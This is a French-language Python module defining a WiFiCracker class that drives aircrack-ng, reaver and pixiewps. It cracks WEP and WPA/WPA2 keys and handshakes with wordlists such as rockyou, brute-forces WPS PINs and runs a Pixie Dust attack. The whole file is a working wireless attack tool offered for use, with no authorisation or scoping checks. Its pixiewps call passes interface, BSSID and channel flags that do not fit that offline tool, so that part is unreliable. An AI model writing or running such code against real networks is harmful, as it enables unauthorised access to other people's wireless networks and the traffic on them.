#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Module de cracking WiFi avancé
"""

import subprocess
import os
import time
import threading
from threading import Thread

class WiFiCracker:
    """Cracker WiFi avancé avec support multi-algorithmes"""
    
    def __init__(self, interface):
        self.interface = interface
        self.cracking = False
        self.current_process = None
        
    def crack_wep(self, capture_file, wordlist=None):
        """Cracker un réseau WEP"""
        print(f"🔓 Démarrage du cracking WEP...")
        
        try:
            if wordlist:
                # Cracking avec wordlist
                cmd = [
                    'aircrack-ng',
                    '-w', wordlist,
                    capture_file
                ]
            else:
                # Cracking automatique
                cmd = [
                    'aircrack-ng',
                    capture_file
                ]
            
            print("🚀 Lancement d'aircrack-ng...")
            process = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)
            self.current_process = process
            
            # Lire la sortie en temps réel
            while True:
                output = process.stdout.readline()
                if output == '' and process.poll() is not None:
                    break
                if output:
                    print(output.strip())
            
            # Vérifier le résultat
            if process.returncode == 0:
                print("✅ Clé WEP trouvée!")
                return True
            else:
                print("❌ Cracking WEP échoué")
                return False
                
        except Exception as e:
            print(f"❌ Erreur lors du cracking WEP: {e}")
            return False
    
    def crack_wpa(self, capture_file, wordlist, essid=None):
        """Cracker un réseau WPA/WPA2"""
        print(f"🔓 Démarrage du cracking WPA/WPA2...")
        
        try:
            cmd = ['aircrack-ng']
            
            if essid:
                cmd.extend(['-e', essid])
            
            cmd.extend([
                '-w', wordlist,
                capture_file
            ])
            
            print("🚀 Lancement d'aircrack-ng...")
            process = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)
            self.current_process = process
            
            # Lire la sortie en temps réel
            while True:
                output = process.stdout.readline()
                if output == '' and process.poll() is not None:
                    break
                if output:
                    print(output.strip())
            
            # Vérifier le résultat
            if process.returncode == 0:
                print("✅ Clé WPA/WPA2 trouvée!")
                return True
            else:
                print("❌ Cracking WPA/WPA2 échoué")
                return False
                
        except Exception as e:
            print(f"❌ Erreur lors du cracking WPA/WPA2: {e}")
            return False
    
    def crack_wps(self, target_bssid, channel):
        """Cracker WPS (WiFi Protected Setup)"""
        print(f"🔓 Démarrage du cracking WPS...")
        
        try:
            cmd = [
                'reaver',
                '-i', self.interface,
                '-b', target_bssid,
                '-c', str(channel),
                '-vv'
            ]
            
            print("🚀 Lancement de reaver...")
            process = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)
            self.current_process = process
            
            # Lire la sortie en temps réel
            while True:
                output = process.stdout.readline()
                if output == '' and process.poll() is not None:
                    break
                if output:
                    print(output.strip())
            
            # Vérifier le résultat
            if process.returncode == 0:
                print("✅ PIN WPS trouvé!")
                return True
            else:
                print("❌ Cracking WPS échoué")
                return False
                
        except Exception as e:
            print(f"❌ Erreur lors du cracking WPS: {e}")
            return False
    
    def crack_pixie_dust(self, target_bssid, channel):
        """Attaque Pixie Dust sur WPS"""
        print(f"🔓 Démarrage de l'attaque Pixie Dust...")
        
        try:
            cmd = [
                'pixiewps',
                '--interface', self.interface,
                '--bssid', target_bssid,
                '--channel', str(channel),
                '--pixie-dust'
            ]
            
            print("🚀 Lancement de pixiewps...")
            process = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)
            self.current_process = process
            
            # Lire la sortie en temps réel
            while True:
                output = process.stdout.readline()
                if output == '' and process.poll() is not None:
                    break
                if output:
                    print(output.strip())
            
            # Vérifier le résultat
            if process.returncode == 0:
                print("✅ Attaque Pixie Dust réussie!")
                return True
            else:
                print("❌ Attaque Pixie Dust échouée")
                return False
                
        except Exception as e:
            print(f"❌ Erreur lors de l'attaque Pixie Dust: {e}")
            return False
    
    def crack_handshake(self, capture_file, wordlist, essid=None):
        """Cracker un handshake capturé"""
        print(f"🔓 Démarrage du cracking de handshake...")
        
        try:
            cmd = ['aircrack-ng']
            
            if essid:
                cmd.extend(['-e', essid])
            
            cmd.extend([
                '-w', wordlist,
                capture_file
            ])
            
            print("🚀 Lancement d'aircrack-ng...")
            process = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)
            self.current_process = process
            
            # Lire la sortie en temps réel
            while True:
                output = process.stdout.readline()
                if output == '' and process.poll() is not None:
                    break
                if output:
                    print(output.strip())
            
            # Vérifier le résultat
            if process.returncode == 0:
                print("✅ Handshake cracké avec succès!")
                return True
            else:
                print("❌ Cracking de handshake échoué")
                return False
                
        except Exception as e:
            print(f"❌ Erreur lors du cracking de handshake: {e}")
            return False
    
    def extract_handshake(self, capture_file):
        """Extraire un handshake d'un fichier de capture"""
        print(f"📡 Extraction du handshake...")
        
        try:
            cmd = [
                'aircrack-ng',
                capture_file
            ]
            
            process = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)
            self.current_process = process
            
            # Lire la sortie pour détecter les handshakes
            handshake_found = False
            while True:
                output = process.stdout.readline()
                if output == '' and process.poll() is not None:
                    break
                if output:
                    if "WPA" in output and "handshake" in output.lower():
                        handshake_found = True
                        print("✅ Handshake WPA détecté!")
                    print(output.strip())
            
            if handshake_found:
                print("✅ Handshake extrait avec succès!")
                return True
            else:
                print("❌ Aucun handshake trouvé")
                return False
                
        except Exception as e:
            print(f"❌ Erreur lors de l'extraction du handshake: {e}")
            return False
    
    def convert_capture(self, input_file, output_file):
        """Convertir un fichier de capture"""
        print(f"🔄 Conversion du fichier de capture...")
        
        try:
            cmd = [
                'aircrack-ng',
                '-j', output_file,
                input_file
            ]
            
            process = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            process.wait()
            
            if process.returncode == 0:
                print("✅ Conversion réussie!")
                return True
            else:
                print("❌ Conversion échouée")
                return False
                
        except Exception as e:
            print(f"❌ Erreur lors de la conversion: {e}")
            return False
    
    def stop_cracking(self):
        """Arrêter le cracking en cours"""
        if self.current_process:
            try:
                self.current_process.terminate()
                self.current_process.wait(timeout=5)
                print("⏹️ Cracking arrêté")
            except:
                try:
                    self.current_process.kill()
                except:
                    pass
            finally:
                self.current_process = None
    
    def get_wordlists(self):
        """Obtenir la liste des wordlists disponibles"""
        common_wordlists = [
            '/usr/share/wordlists/rockyou.txt',
            '/usr/share/wordlists/rockyou.txt.gz',
            '/usr/share/wordlists/fasttrack.txt',
            '/usr/share/wordlists/metasploit/unix_passwords.txt',
            '/usr/share/wordlists/metasploit/common_passwords.txt'
        ]
        
        available_wordlists = []
        for wordlist in common_wordlists:
            if os.path.exists(wordlist):
                available_wordlists.append(wordlist)
        
        return available_wordlists
    
    def list_wordlists(self):
        """Lister les wordlists disponibles"""
        wordlists = self.get_wordlists()
        
        if not wordlists:
            print("❌ Aucune wordlist trouvée")
            return
        
        print("\n📚 Wordlists disponibles:")
        print("-" * 50)
        
        for i, wordlist in enumerate(wordlists, 1):
            size = os.path.getsize(wordlist) if os.path.exists(wordlist) else 0
            size_mb = size / (1024 * 1024)
            print(f"{i}. {wordlist} ({size_mb:.1f} MB)")
        
        print("-" * 50)
        print(f"Total: {len(wordlists)} wordlists\n")
